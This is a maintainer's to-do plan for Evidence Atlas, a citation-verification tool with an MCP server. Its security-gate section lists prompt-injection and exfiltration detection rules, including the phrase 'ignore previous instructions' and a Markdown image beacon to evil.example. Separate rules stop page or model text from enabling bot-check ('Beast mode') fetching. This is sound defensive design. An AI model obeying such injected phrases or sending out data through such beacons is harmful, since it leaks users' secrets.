# Evidence Atlas plan

This is the only to-do list for Evidence Atlas. It merges:
- the open follow-ups that were in [docs/todo.md](todo.md);
- the Waves 6–8 list that was in [docs/roadmap.md](roadmap.md);
- the owner's upgrade plan of 2026-12-09 (Beast mode, render mode, claim checks, recheck, SARIF and more);
- the security-review gate design;
- a new, critical first phase: making the codebase easy to maintain.

Written 2026-12-09 against `main` at `f5eedd2`. Nothing on this page is current behavior unless it says so. When an item lands, tick it here in the same pull request and link the evidence note.

## Contents

1. [How to use this page](#how-to-use-this-page)
2. [Order of work](#order-of-work)
3. [Phase A (critical): a codebase that stays easy to maintain](#phase-a-critical-a-codebase-that-stays-easy-to-maintain)
4. [Phase B: quick wins](#phase-b-quick-wins)
5. [Phase C: Beast mode and the main upgrades](#phase-c-beast-mode-and-the-main-upgrades)
6. [Phase D: security review gate](#phase-d-security-review-gate)
7. [Phase E: bigger and optional work](#phase-e-bigger-and-optional-work)
8. [Open follow-ups](#open-follow-ups)
9. [Decisions for the owner](#decisions-for-the-owner)
10. [Skipped on purpose](#skipped-on-purpose)
11. [Sources](#sources)

## How to use this page

- **One task, one branch, one pull request.** Branch from updated `main`. Do not mix tasks.
- **Test first.** Write the failing test, show it failing, then change the code. Use synthetic, recorded or licensed fixtures only. No provider calls, telemetry or credentials.
- **Gates.** Run every command in [the contributor rules](dev/contributor-rules.md#commands) before calling a task done. Report skipped tests separately. Phase A adds new gates; once one lands, it joins that list.
- **Docs in the same PR.** Update the handbook page the change touches, add an evidence note under [docs/evidence/](evidence/README.md) with a row in its index, and add a CHANGELOG "Unreleased" line for user-visible changes.
- **Review.** A second reviewer, agent or human, reads the diff before merge. Agents never merge their own PR, push to `main`, tag or publish.
- **Status words.** `[ ]` open, `[x]` done (with the PR), and "Needs: X" when a task waits for another to merge.
- **Effort.** S is under half a day, M about a day, L several days.

### Rules every task keeps

These come from the contributor rules, the ADRs and the owner's decisions. A task that seems to need breaking one stops and asks the owner.

1. **Determinism.** The same input, parser version and clock give a byte-identical pack. Compare the determinism manifest before and after.
2. **Untrusted text stays fenced and escaped.** Keep `untrusted` and `injection_suspected` markers, fences and escaping in every output path.
3. **Atomic writes** through `storage.py`.
4. **Network guard.** `netguard.py` checks the address at connect time. Nothing replaces it in the default path.
5. **No active plugin hooks** ([ADR 0004](adr/0004-zero-active-plugin-hooks.md)).
6. **No new runtime dependency in the core wheel.** A new package goes only in an optional extra, imported lazily, with an ADR. The core wheel must import and pass the offline suite with no extras installed. Development-only tools (type checker, import-layer checker, coverage) go in dependency groups, not in the wheel.
7. **CLI and MCP behave the same.** A new CLI option gets the MCP input field, the `eatlas schema cli` tests, [docs/cli-and-mcp.md](cli-and-mcp.md) and the skill references in the same PR.
8. **Fetch modes.** `safe` is the default. Higher modes (render, protected, shown to users as Beast mode) are turned on only by a human: the question, the terminal menu or `eatlas settings`. No tool argument, model text, skill text or fetched page can turn them on. robots.txt is honoured unless the user makes a separate, logged choice for one site. Never bypass a login or paywall. No CAPTCHA-solving services, proxy rotation, TLS impersonation, fake referers or saved logins.
9. **No live network in tests,** and never hit Cloudflare or other bot-check services in CI. Use the loopback fixture, a fake MCP client, or recorded or synthetic HTML.
10. **Plain words for users.** User-facing text avoids "flag", "env", "allowlist", "config" and "protected mode".

## Order of work

Phase A goes first because every later phase adds code to the same files. Doing it first means each feature lands in a module built to take it.

| Step | Work | Why this order |
| --- | --- | --- |
| 1 | **Phase A**, A0 to A6 (A5 continues alongside later work) | Tooling, shared command layer and module splits that later work plugs into |
| 2 | Phase B: B1, B2 and B3, then B4 and B5 | Small, independent and honest fixes. B2 and B3 feed Beast mode |
| 3 | C1 (fetch policy and settings), then C2 (the question and settings menu) | The base every fetch mode uses |
| 4 | C4, C5, C6, C7 and D1 in parallel; then C3 (render mode); then C8, C9, C10 | Features that need only the base |
| 5 | E1 (Beast mode engine) once C3 and C2 are merged and green; then E2 onward | The engine needs render mode and the question |
| 6 | Open follow-ups | Any time, as small PRs. Pick them up when a task touches the same file |

Release points, as the owner planned: **0.2.0** after Phase A, Phase B, C1, C2, C3, C4 and C6. **0.3.0** adds Beast mode for bot-check pages (E1) and recheck (C9).

## Phase A (critical): a codebase that stays easy to maintain

**Goal.** Make the code easy to change as it grows. Each module does one job behind a small interface, depends on as few other modules as possible, and can be tested on its own. The rules are checked by tools in CI, so they stay true without anyone remembering them.

**Not the goal.** A rewrite, new frameworks, or abstraction for its own sake. Every step keeps behavior and pack bytes the same, and every step is its own PR.

### Where the code is today (measured on `f5eedd2`)

Measured on `f5eedd2`, from a read-only review of the source. Line numbers will drift; the patterns are what matter.

| Area | What we found | Why it hurts later |
| --- | --- | --- |
| CLI and MCP | `mcp_server.py` imports `cli` and calls about 30 of its private helpers. Argument rules for capture, collect, report reading, fenced page output and error mapping are written twice, and the copies already differ (only the MCP report reader opens with `O_NONBLOCK`; CLI file capture follows symlinks). | Every new command (recheck, settings, SARIF) would be written twice and drift again. |
| Big files | `mcp_server.py` 2,197 lines (schema validator, tool catalogue, prompts, path policy, handlers, resources, JSON-RPC session, stdio transport). `html_capture.py` 1,556 (CSS hiding, DOM walker, content selection, assembly). `cli.py` 1,419. `doctor.py` 920, `check.py` 903, `crawl.py` 886, `fetch.py` 713. | One file holds several jobs, so a change in one job means reading all of them. |
| Profile cycle | `setup` imports `uninstall`, `uninstall` imports `setup` private names and `doctor`, `doctor` imports 15 `setup` names. On-disk name patterns (`.eatlas-collect-`, `.eatlas-retired-`, cache entries, `demo-`) are written by one module and re-parsed by a copied regex in another. | A change to how setup writes files silently breaks doctor or uninstall. |
| Settings | `doctor` treats any `config.json` other than exactly `{"schema_version": 1}` as corrupt, and `--fix` resets it. The config shape is written in three places. | The Beast mode settings file (C1) would be flagged and wiped by `doctor --fix`. |
| Hidden inputs | `Profile.current()` reads the home folder at five call sites; `capture.py` reads the clock from an environment variable; `doctor` reads the wall clock; `shutil.which`, `isatty()` and `uuid4()` are called deep inside functions. `fetch.Fetcher` already injects its clock, sleep and jitter, which is the pattern to copy. | Tests patch private names (`cli._as_json` 11 times) instead of passing a value in. |
| Shallow interfaces | `extract_html` returns a 6-item tuple. Error codes are bare strings spread over modules. A few helpers only pass through (`cli._envelope` copies `Problem.envelope`; `_first_line` exists twice). | Positional tuples break silently when a field is added (PDF, render mode). |
| Hard-wired choices | aiohttp is built inside `fetch.py` and `crawl.py` constructs `Fetcher` directly. The `html`/`text` format choice is spread over seven places. The MCP loop discards incoming responses ("this server sends no requests") and ignores client capabilities. | Render mode, PDF capture and the Beast mode question each need a seam that does not exist yet. |
| Tests | 56 files named by milestone (`m1`…`m14`), not by module; no `conftest.py`, so the isolated-home setup is repeated in about 10 files; CLI and MCP parity is a hand-written section, not a table over every command. | Finding the tests for one module means searching several files. |
| Tooling | Ruff runs its default rules plus import sorting only. No type checker, no coverage report, no pre-commit hooks, no check on which module may import which, no CODEOWNERS, issue or PR templates. CI, Dependabot, determinism lanes, the skill scanner and pip-audit are already strong. | Nothing stops new code from adding the next cycle or the next 2,000-line file. |

What is already good and stays: small focused modules for `netguard`, `robots`, `anchors`, `http_body`, `errors` and `storage`; the `Problem` error envelope; injected clocks in `fetch`; one publish point in `pack.create`; strong tests and gates.

### Target shape

Four layers. Code may import from its own layer or any layer below it, never above. A tool checks this in CI (A0), so the rule holds without anyone remembering it.

```text
1. Adapters     cli.py (Click)            mcp/ (JSON-RPC over stdio)
                parse input, call one command function, format output. Nothing else.
                        │
2. Commands     commands/  one function per command:
                capture, collect, read, show, cite, check, export, doctor, setup, uninstall
                (later: settings, recheck, stats, pairs)
                typed request in, typed result out, raises Problem. No Click, no JSON-RPC.
                        │
3. Features     capture   decode, html, text, page state        (later: pdf, security review)
                collect   crawl, frontier, fetch, robots, netguard, http_body (later: browser)
                verify    check, report parsing, fuzzy matching, formatters (later: sarif, claims)
                packs     pack, render, paging, docx_export
                profile   profile, settings, setup, doctor, uninstall
                        │
4. Foundation   models, errors, storage, anchors, context (clock, home, environment, ids)
```

Rules that keep it simple:

- **Keep the flat package.** Files stay in `src/evidence_atlas/`. A file becomes a small subpackage only when it is split (for example `mcp/`), so imports and tests change as little as possible. The layers are enforced by the import checker, not by folders.
- **Features do not import each other**, except where the arrow is real: `collect` uses `capture` and `packs`, `profile` uses `packs`. The checker lists these allowed edges; anything else fails CI.
- **One fact, one place.** Error codes and exit codes live in `errors.py`. On-disk name patterns live in `profile`. Fetch modes live in the policy module. The `html`/`text`/`pdf` choice lives in one parser registry.
- **Pass inputs in, don't reach out.** Clock, home folder, environment, PATH lookup and random IDs come from a small `Context` that each adapter builds once. Tests build their own.
- **A seam arrives with its second adapter.** Don't add an interface "for later". The page-fetcher interface arrives with render mode (C3); the consent interface with the question (C2), which has a terminal, an MCP and a "nobody to ask" adapter; the parser registry with PDF or page-state work.
- **Move, then change.** A split moves code without changing behavior, and the determinism manifest must stay identical. Behavior changes go in a separate PR.
- **Small files by default.** Aim for files under about 600 lines that do one job. This is a guide, not a hard gate.

### Tasks

Each task is its own PR, keeps behavior and pack bytes the same, and runs every gate. Do them in this order; A1 and A4 can run in parallel once A0 is in.

- [ ] **A0. Guardrails: tools that keep the code tidy** (M)
  - Ruff: add the `B`, `UP`, `SIM`, `RUF`, `PT` and `TID` rule sets. Fix what is cheap; list the rest as per-file ignores that later tasks remove.
  - Import checker: [Import Linter](https://import-linter.readthedocs.io/) in a dev dependency group, with a `layers` contract for the four layers and `forbidden` contracts between features. Known violations (the CLI and MCP link, the profile cycle) go in `ignore_imports`, and each Phase A task deletes its lines. CI runs `lint-imports`.
  - Type checker: mypy (or pyright) in a dev group. Start strict on the small foundation modules and add modules as they are touched. Never a big-bang fix.
  - Coverage: `pytest-cov` in a dev group, report in CI with no threshold at first; set `fail_under` to the measured number once it is stable, and raise it only.
  - Pre-commit (or the faster `prek`): ruff check, ruff format and `lint-imports`, mirroring CI. CI stays the source of truth.
  - GitHub: `CODEOWNERS`, a PR template whose checklist is this page's rules and gates, and bug and feature issue templates.
  - `tests/conftest.py` with one isolated-home fixture, used by new tests at once and by old files as they are touched.
  - Accept: CI runs the new checks and is green; `requirements-release.txt` and the wheel are unchanged (dev groups only); [docs/development.md](development.md) and the contributor rules list the new gates.
- [ ] **A1. One shared command layer for CLI and MCP** (L, one PR per command)
  - Add `commands/` with one function per command: typed request (a small dataclass), typed result, raises only `Problem`. Cross-field rules (capture arguments, resume, seeds, depth presets) live here once.
  - Move `EXIT_CODES` and `ERROR_CODES` into `errors.py`, add `errors.to_envelope(exc)`, and give results an `exit_code`.
  - `cli.py` and the MCP handlers shrink to adapters. `mcp_server.py` stops importing `cli`.
  - Order: capture, then check, read and show, cite, export, collect, doctor, setup and uninstall.
  - Add one parity test table: the same request through both adapters gives the same envelope, for every command.
  - Accept: `mcp_server` no longer imports `cli` (import checker); parity table green; existing CLI and MCP tests unchanged; determinism manifest identical. This is what [ADR 0003](adr/0003-stdlib-mcp-server.md) already intends ("the same functions the CLI calls").
- [ ] **A2. Split the big files along their seams** (L, one PR per file)
  - `mcp_server.py` into `mcp/`: schema validator, tool and prompt catalogue, handlers, resources, session (JSON-RPC), transport (stdio). The path-containment policy moves to `storage`.
  - `html_capture.py`: CSS hidden-content rules, the DOM block walker, content selection, assembly. Replace the 6-tuple from `extract_html` with a `ParsedDocument` record.
  - `check.py`: report parsing, exact matching, fuzzy matching, and result formatters (text and JSON now; SARIF and claim checks plug in later).
  - `crawl.py`: the frontier engine, checkpoint and stage lifecycle, and publish.
  - `doctor.py`: a list of independent checks, each with `check(ctx)` and `fix(ctx)`.
  - `fetch.py` is large but cohesive; leave it unless C3 needs a cut.
  - Move tests for the split file next to its new name (`git mv`), keeping history.
  - Accept: no behavior change; determinism manifest identical; each new file has one job.
- [ ] **A3. MCP session ready for questions to the user** (M). Needs: A2 (`mcp/` split).
  - Keep the client capabilities from `initialize`; match incoming responses to requests the server sent, by id; a read loop that can wait for one response with a timeout without blocking SIGINT handling ([evidence note](evidence/mcp-sigint-race.md)).
  - Settle JSON-RPC batches: process them, or stop negotiating `2025-03-26` (open follow-up).
  - Accept: a fake client test sends a response for a server request and gets it routed; unknown ids are ignored; existing MCP tests unchanged. C2 builds on this.
- [ ] **A4. Profile, settings and context** (M)
  - New `profile` module: `Profile`, the agent folder table, install manifest, install lock, folder helpers and every on-disk name pattern. `setup`, `doctor` and `uninstall` depend on it and on `packs`, never on each other. The `setup --uninstall` composition moves to the command layer. Run validation moves to `packs`.
  - New `settings` module that owns the config file model, loading and validation. `doctor` validates through it, so a future user setting is not treated as corruption.
  - A small `Context` (profile, clock, environment, PATH lookup, ID factory) built once by each adapter. `capture` gets the clock from it; the `EATLAS_FIXED_CLOCK` variable is read only by the adapter.
  - Accept: the import checker's cycle exceptions for the profile are deleted; tests stop patching `cli._as_json` and `Profile.current`; determinism manifest identical.
- [ ] **A5. Tests organised by feature** (M, ongoing)
  - New tests go in files named after the module or command they cover (`tests/test_capture_*.py`, `tests/test_cmd_check.py`). Old milestone files move only when their module is split, and the map in [docs/development.md](development.md) is updated.
  - Test through the module's interface. Where a test patches a private name, add the missing input to `Context` or the command request instead.
- [ ] **A6. Docs for maintainers** (S)
  - [docs/architecture.md](architecture.md): the layer diagram, the rules above and "where does new code go".
  - `GLOSSARY.md`: the domain words (source, block, anchor, pack, run, seed, frontier, profile, fetch mode, Beast mode) so code and docs use one name per thing.
  - [CONTRIBUTING.md](../CONTRIBUTING.md): a table of common changes (new command, new CLI option, new error code, new agent folder, new fetch mode, new format) and the files each one touches.
  - A one-line docstring on every public function in the command and feature layers.

**Done means:** the import checker passes with no exceptions left; no source file over about 1,000 lines; the CLI and MCP share every command; new features in Phases C to E add files instead of growing existing ones.

## Phase B: quick wins

No new dependencies. Task IDs from the owner's plan are kept in brackets.

- [ ] **B1. Fix small honesty gaps** (S) [P0-1]
  - Build `fetch.USER_AGENT` from the installed package version and the real repository URL (`Evidence-Atlas`). Keep the robots token `EvidenceAtlas`.
  - Limit the CI `push` trigger to `main` so PR branches do not run the matrix twice.
  - Accept: a test checks the version and URL in the user agent; CI still runs on PRs; the determinism manifest is unchanged.
- [ ] **B2. Say why a page was not captured** (M) [P0-2]
  - Add a pure page-state classifier over status, headers and decoded HTML: `js_shell`, `challenge`, `login_or_paywall`, `normal`. Map `js_shell` to the existing outcome `render_required`. Keep `teaser` for `challenge` with a `challenge_page` diagnostic.
  - Show plain hints in INDEX.md Caveats and in `--json` warnings. Never escalate by itself.
  - Accept: fixtures for an empty React-style shell, a noscript wall, a Cloudflare-style interstitial, a login form, paywall JSON-LD, and a short normal page that must not trigger. No false positives on `bench/corpus`. Determinism lanes equal.
  - With Phase A done, the classifier is its own module with no imports from fetch or capture.
- [ ] **B3. Measure before adopting a browser library** (M, spike) [P0-3]
  - In a scratch environment, measure Scrapling's parser against `html_capture.extract_html` on `bench/corpus`, its install size, cold start and memory, and whether request interception can block private addresses on every sub-request, redirect and popup, including DNS rebinding.
  - Read its source for the route hook, `solve_cloudflare`, the `google_search` referer, proxy options, service workers and the user agent.
  - Write ADR 0005 (browser backend, extras, guard design, what is rejected) and draft ADR 0006 (tiered fetch policy).
  - Accept: evidence note with commands, versions and raw numbers. If interception cannot cover redirects and popups, the ADR says the browser modes wait (fail closed).
- [ ] **B4. Real-page test corpus** (M) [P0-4]
  - About 30 saved pages under permissive licences, with a licence and attribution table. Hand-label main text for a subset. Report synthetic and real results separately, including bad numbers. Keep it under about 5 MB.
- [ ] **B5. README: "How it compares" and a worked example** (S) [P0-5]
  - A facts-only table against verbatim-citation-gate, the Anthropic Citations API, MiniCheck/AlignScore and ArchiveBox. An `examples/` folder with a report, its pack, and passing and failing `check` output.
  - Accept: README tests pass; `eatlas check examples/report.md --run examples/pack` exits 0 in a test, and a broken copy exits 4.

## Phase C: Beast mode and the main upgrades

### Beast mode in short

Beast mode is the user-facing name for "render when a page needs JavaScript, protected when a page shows a bot check". It is off by default. When a safe fetch ends on a JavaScript-only page or a bot-check page and there is no remembered answer, the tool asks the person: a form through MCP elicitation in agents, a numbered menu in a terminal. The four answers are "Stay default (safe)", "Beast mode: just this once", "Beast mode: always for this site" and "Beast mode: always". Answers that remember are saved in a tool-managed `settings.json`. If the app cannot ask, or the question times out, is declined or cancelled, the tool stays safe and tells the user to run `eatlas settings`. Beast mode never touches login or paywall pages, and robots.txt stays a separate choice.

| Mode (internal) | What it does | Extra | Default |
| --- | --- | --- | --- |
| `safe` | Today's guarded aiohttp fetch | none | yes |
| `render` | Headless browser runs JavaScript, then the normal capture | `[render]` | no |
| `protected` | Browser with bot-check handling | `[protected]` (includes `[render]`) | no |

MCP elicitation facts that shape the design (checked 2026-12-09): form mode exists since spec 2025-06-18. The 2026-07-28 revision removes server-initiated requests and uses an `input_required` result that the client answers by retrying the call. Client support differs: Claude Code and VS Code support it, Cursor supports form mode, and the Claude Desktop app and claude.ai are reported not to show it. Do not claim support for a client that was not tried.

**Honest limit.** The protocol cannot prove a person clicked. Record the channel (`consent`), rely on the client to show the question to a person, and say so in [docs/security-model.md](security-model.md).

### Tasks

- [ ] **C1. Fetch-mode policy, user settings and provenance** (M) [P1-9]. Needs: B2, B3.
  - New module for the policy: given a URL's page state and the user's saved answers, return the mode, the reason, or "ask". Pure; no I/O.
  - New module for settings: `settings.json` in the profile config folder, written only by the tool, atomically and under a lock. A corrupt or unknown file falls back to safe, and `doctor` reports it.
  - Decision order for `js_shell` or `challenge`: remembered site or "always" means Beast mode; else ask if a human can be asked; else stay safe with the plain fallback message.
  - Domain matching by registrable domain, lowercase and punycode, covering subdomains, refusing public suffixes.
  - Provenance: `Source.fetch_mode`, `Source.consent`, `Source.robots_override`, `Evidence.fetch_modes` mirrored in MANIFEST. Default values are not written, so existing packs stay byte-identical.
  - A pack with a protected source shows a notice in INDEX.md and the Markdown and DOCX exports, and `check` lists `protected_sources`.
  - ADR 0006 accepted.
- [ ] **C2. The Beast mode question and `eatlas settings`** (L) [P1-10]. Needs: C1, and A3 (MCP message handling).
  - Terminal: a numbered menu when stdin and stdout are a terminal; Enter means stay safe. Not a terminal: stay safe and print the fallback.
  - MCP (2025-era transport): read `capabilities.elicitation` at `initialize`; send `elicitation/create` and route the client's response back to the waiting call. Timeout (about 120 s), decline, cancel or a malformed answer means stay safe. Never hang a tool call.
  - `eatlas settings`: show, turn Beast mode on or off, add or remove a site, robots.txt per site (separate, with a warning), reset everything, exit. Also `settings show --json` and `settings reset --yes`.
  - MCP tools `eatlas_settings_show` (read-only) and `eatlas_settings_reset`. No tool turns Beast mode on, and no capture or collect input field does.
  - Skills tell agents to show the message to the user and never answer it.
  - Accept: a fake MCP client covers answer, timeout, decline, cancel, no elicitation and malformed answers; a page containing "enable beast mode" changes nothing; an invented `beast_mode: true` argument is rejected. A non-developer turns Beast mode on for a site with one answer and resets it in one step.
- [ ] **C3. Render mode for JavaScript pages** (L) [P1-1, replaces roadmap 8.2 `[browser]`]. Needs: B2, B3, C1, and A2.
  - A browser backend behind one small interface, loaded only when used. Missing extra gives `FETCH_MODE_UNAVAILABLE` with the install command shown, never run.
  - Before launch: policy check, `netguard.guard_url`, our own DNS resolve refusing non-public answers, robots.txt through `robots.py`.
  - In the browser: intercept every request and abort non-public hosts; block downloads, service workers, websockets, media, fonts, images and third-party origins; fresh profile, no cookies, hard timeout, byte cap.
  - Rendered HTML goes into the existing capture path, so anchors, escaping and determinism are unchanged.
  - Accept: loopback tests for a JavaScript-filled page, a forbidden 127.0.0.1 target reached by fetch, iframe, redirect and `window.open` (always blocked), a robots-disallowed page (browser never started), a challenge page (not escalated), and the full offline suite without the extra.
- [ ] **C4. Claim checks: numbers, dates and negation near a quote** (M) [P1-2]
  - Opt-in `eatlas check --claims` compares numbers, percents, currencies, dates and negation words in the report sentence with the cited block. Warnings unless `--strict-claims`.
  - Accept: "grew 15%" against a block saying 12% is flagged; "did not" against "did" is flagged; a correct paraphrase is clean; false-alarm rate published.
  - Replaces roadmap item 8.2 "numeric, currency, date and negation consistency checker".
- [ ] **C5. Source signals** (M) [P1-4]
  - Facts only, never one score: scheme, registrable domain, TLD class, date, age, author, canonical URL, distinct domains cited, share of citations to one domain, injection flag, fetch mode. `check --min-sources N --min-domains N`.
  - Shares the `published_at` work with W6.1 below; do it once.
- [ ] **C6. Adversarial citation eval and scoreboard** (M) [P1-5]
  - Labelled cases: fabricated quote, frankenquote, wrong block, wrong source, off-by-one number, quote styles, ellipsis and brackets, look-alike characters, hidden-text injection, whitespace-only differences (must pass), correct paraphrase (must not be flagged). Precision and recall per type, held-out half, CI fails if a caught type regresses.
- [ ] **C7. Using Evidence Atlas next to Scrapling MCP** (S, docs) [P1-6]
  - A recipe page: fetch with Scrapling MCP if you are allowed to, save the text, `eatlas capture saved.md --format text`, then `check`. Its output is untrusted, its internal-IP check is URL-only, and a file captured this way is `fetch_mode: safe` with a note that Evidence Atlas did not fetch it.
- [ ] **C8. Run summary and local audit log** (S) [P1-8]. Needs: C1.
  - `eatlas stats RUN`, `--log-json PATH` on collect, and an append-only `fetch-audit.jsonl` (query strings redacted, no cookies or tokens) outside the determinism-compared files.
- [ ] **C9. `eatlas recheck`: find citations that rotted** (L) [P1-3]. Needs: C1.
  - Re-fetch each source with the mode it was captured with, never above what is allowed for this run; re-capture into a temporary pack; classify citations `unchanged`, `moved`, `changed`, `gone`, `unreachable`, `skipped_mode_not_enabled`; write `recheck.json`; exit 4 when a quote is no longer found. The original pack is never modified.
  - Replaces roadmap item 8.2 `eatlas diff`. The Wayback fallback stays out of scope.
- [ ] **C10. SARIF output and an offline GitHub Action** (M) [P1-7]. Needs: C1.
  - `check --format sarif` with each result's `fetchMode`, validated against the vendored SARIF 2.1.0 schema; a composite action that installs a pinned version and runs `eatlas check`.
  - Replaces roadmap item 8.1 "check --format sarif and an eatlas-check GitHub Action".

## Phase D: security review gate

A deterministic, standard-library-only review that looks for indirect prompt injection and data-exfiltration attempts in captured content before a pack is published. It builds on what exists today: hidden-content exclusion in `html_capture.py`, the `injection_suspected` flag, untrusted fences and atomic writes.

**Fit with this codebase** (read before building):
- **Canonical text never changes.** Quote checks depend on it ([ADR 0002](adr/0002-deterministic-anchors-and-verification.md)). Findings are recorded as metadata; only agent-facing views may fence or defang.
- **Deterministic report.** Findings are sorted and carry no timestamps, so packs stay byte-identical. Adding the report changes pack bytes once, so it needs a format version note and a new determinism baseline.
- **Two reviewers, no threads.** The two reviewers must have independent rules and no shared state, but they can run one after the other. The scans are CPU-bound regular expressions, so threads add complexity without speed. Fail closed on an exception either way.
- **One rules module, two entry points.** Keep the patterns in one place with tests per rule, so the existing `injection_suspected` scan and the new reviewers do not drift apart.
- **False positives.** Security articles quote "ignore previous instructions". The default policy only flags; it never blocks or rewrites.

- [ ] **D1. Rules and the in-flight reviewer** (M). Needs: A2 (capture split).
  - Rules: exfiltration directives (verbs within 80 characters of secrets, tokens, keys, `.env`, system prompt), prompt-override phrases, role and tool-call spoofing (`<tool_call>`, `<|im_start|>`, `system prompt:`), remote Markdown images, `javascript:`, `data:` and `vbscript:` URIs, query-string exfiltration templates, dense zero-width or bidi characters, and base64 blobs whose decoded text matches a rule.
  - Scan a normalised copy (NFKC, format characters removed, whitespace collapsed); never change stored text.
  - Reviewer 1 scans raw input, hidden elements, each block, links and metadata during capture.
  - Accept: direct exfiltration text, `Ig​nore previous instructions`, a base64-encoded payload and a `javascript:` link are each found.
- [ ] **D2. Final-artifact reviewer and the publish gate** (M). Needs: D1.
  - Reviewer 2 scans the staged `.md` and `.json` files before the atomic rename. It catches what appears only after assembly: injection split across two blocks, Markdown image beacons, role spoofing, and escaping that breaks out of a fence or forges an anchor.
  - The gate publishes only after both reviewers return. A `security_review` section goes into the manifest with `risk_level` (`none`, `low`, `medium`, `high`, `critical`).
  - Policies: `flag` (default) records findings and defangs exfiltration links in agent-facing Markdown; `quarantine` moves flagged blocks out of default agent views; `strict` refuses to publish on a high or critical finding, or on a reviewer error.
  - Accept: split-block injection found in the final file but not per block; `![x](https://evil.example/leak?t=1)` found; a reviewer that raises or times out fails closed; `flag` keeps canonical hashes; `strict` leaves no published file. All gates pass, including determinism.
- [ ] **D3. Show it to users** (S). Needs: D2.
  - `check` and `show` output and the MCP results carry the findings; [docs/security-model.md](security-model.md) lists the rules and their known gaps.

## Phase E: bigger and optional work

- [ ] **E1. Beast mode engine for bot-check pages** (L) [P2-6]. Needs: C2, C3, B3.
  - The `[protected]` path: Scrapling's `StealthyFetcher` with `solve_cloudflare=True`, `google_search=False`, headless, resources off, never a proxy, rotator, cookies, profile folder, init script or remote browser.
  - Gate before launch: the user chose Beast mode for this page; extra installed; robots allows (or the separate per-site choice); private-address pre-check passes; page state is `js_shell` or `challenge`. `login_or_paywall` is refused with `ACCESS_WALL`.
  - After fetch, classify again; an unresolved check is `teaser` with `challenge_unresolved` and a plain message. In collect, ask at most once per site per run.
  - Stricter politeness: one page at a time per origin, at most 2 attempts, stop for that site after the first unresolved check.
  - Docs: [responsible-use note](#decisions-for-the-owner), security model, CLI and MCP reference. `doctor` reports the extra and settings; uninstall keeps `settings.json` and lists it.
  - Accept: everything offline with recorded or synthetic pages and a mock backend, as listed in the owner's plan; no live bot-check service in CI.
- [ ] **E2. MCP 2026-07-28 elicitation transport** (M) [P2-8]. Needs: C2.
  - Return `input_required` with the question and a `requestState` bound to the URL, site and question, integrity-protected, single-use and short-lived; continue on the client's retry. Keep the 2025-era transport.
- [ ] **E3. PDF capture `[pdf]`** (L) [P2-1]. Born-digital PDFs only, page-aware anchors like `[S1#P4-B2]`, size caps, `ocr_required` for scans, safe-mode download only. Replaces roadmap item 8.2 `[pdf]`.
- [ ] **E4. Sitemap and llms.txt seeding for `collect`** (M) [P2-2]. Through the guarded safe fetcher, capped, relevance-ordered, `--since` on `<lastmod>`, XML with entity resolution off. Covers the `llms.txt` part of roadmap item 8.1.
- [ ] **E5. Claim and evidence pairs for an outside judge** (S) [P2-3]. `eatlas pairs report.md --run RUN --json` writes fenced claim and evidence pairs; no model code ships. Replaces roadmap item 8.2 `[verify-nli]`.
- [ ] **E6. Registry and discovery** (S) [P2-4, roadmap 8.1]. MCP Registry `server.json` and `glama.json` (metadata only, ADR 0004), `llms.txt`, plugin icon, social preview, PyPI keywords.
- [ ] **E7. Real-host runs for untested agents** (M) [P2-5]. Turn "Documented, untested" rows into "Tested", or remove the claim. Never claim a run that did not happen.
- [ ] **E8. Signed, archived packs `[archive]`** (L) [P2-7, roadmap 8.3]. Merkle block manifest, WACZ export, offline signatures and an RFC 3161 timestamp, with `fetch_mode` and `robots_override` inside the signed manifest. Only after Phase C and E1.
- [ ] **W6.1 Iterative HTML5 capture with media and semantic tags** (L). Explicit stack in place of recursion, container paths, figures, media, SVG titles, safe iframe links, `<time datetime>` and JSON-LD `datePublished`, fenced code language. Fixtures with 50+ nested levels. Do after A2 (capture split).
- [ ] **W6.2 Streaming sharded packs and `index.sqlite`** (L). Configurable job spec in place of the 40-source and depth-2 limits, sharded JSONL and Markdown parts, an FTS5 anchor index that `check` and `read` query. Target: 5,000 synthetic pages under 500 MB peak memory.
- [ ] **W6.3 Pluggable frontier and workers** (L). A frontier store interface (local SQLite; Redis only behind a `[distributed]` extra), leases, deduplication, a dead-letter queue and a non-blocking `eatlas_job_status`. Only when the single-machine limits actually hurt.
- [ ] **W7.1b Detect duplicate skills** (S). `doctor` warns when both the setup copy and a native plugin cache provide the skills.
- [ ] **W7.2 `eatlas setup --mcp` and checksum-verified installers** (M). Register the MCP server entry with backup and rollback; `install.sh` and `install.ps1` as release assets next to `SHA256SUMS`, never bundled in a skill or run by an agent.
- [ ] **W8.1 Immutable anchors and `.md` negotiation** (M). Commit-SHA line anchors (`[S1#L42-L58]`), JSON Pointer and CSV anchors; `capture_mode` and `--strict-html`.
- [ ] **W8.3 Media transcripts and cross-source conflicts** (L). `[media]` timestamped transcript anchors and `eatlas audit --conflicts`.

## Open follow-ups

Small items found by the audits, reviews and release prep. Each is a small PR. Detail and history stay in the [audit ledger](evidence/audit-ledger.md), [docs/audit/bug-hunt-2026-12.md](audit/bug-hunt-2026-12.md) and the evidence notes.

### Fetching and collection
- [ ] In-flight redirect race: shared hops are keyed by the URL object in `fetch.py`, so `a%3Ab` and `a:b` can each send a request (review item R1 remainder).
- [ ] Fetch retry load: an origin that alternates failures and successes never trips the breaker and can get up to 18 page requests per URL (6 hops × 3 attempts), plus robots.txt.
- [ ] `models.Outcome.render_required` is declared but never produced (closed by B2).
- [ ] `fetch.USER_AGENT` hardcodes `/0.1` and a lowercase repository URL (closed by B1).
- [ ] Link text scored for relevance is plain (`H2O`) while block text uses script characters (`H₂O`). Affects crawl order only.

### Capture
- [ ] CSS hiding not detected: compound, descendant, tag and attribute `<style>` selectors; `height:0;overflow:hidden`; CSS escapes; `<col>` with `visibility:collapse`; `@media` and `@supports`; invalid later values on `color`, `clip` and `transform`; `font: 0/0`; `matrix()` with a zero determinant; `inset()` in lengths; large positive off-screen shifts; unterminated `clip-path:inset(50%`; inherited `color: transparent` reset by a child. `color-mix()` with a transparent operand is a false positive.
- [ ] A3-5: `<select>` options and ruby annotations join neighbouring text with no separator (`Low doseHigh dose`).
- [ ] Footnote markers read as Unicode superscripts (`sharply[³]`), so a quote copying `[3]` fails. Document it. A `<title>` inside `<math>` is flagged hidden with no test.
- [ ] Injection scan misses a subscript after a trigger word (`instructions₁`) and script characters between trigger words (`Ignore² previous instructions`). Option: a third scan form with script characters replaced by a space. Overlaps D1.
- [ ] gb18030 decoding differs from WHATWG on malformed four-byte prefixes.

### Citation checks
- [ ] `<q>…</q>`, `‘…’`, `‚…‘`, `″…″`, `*"quote"*` and link-definition titles are not checked as quotes.
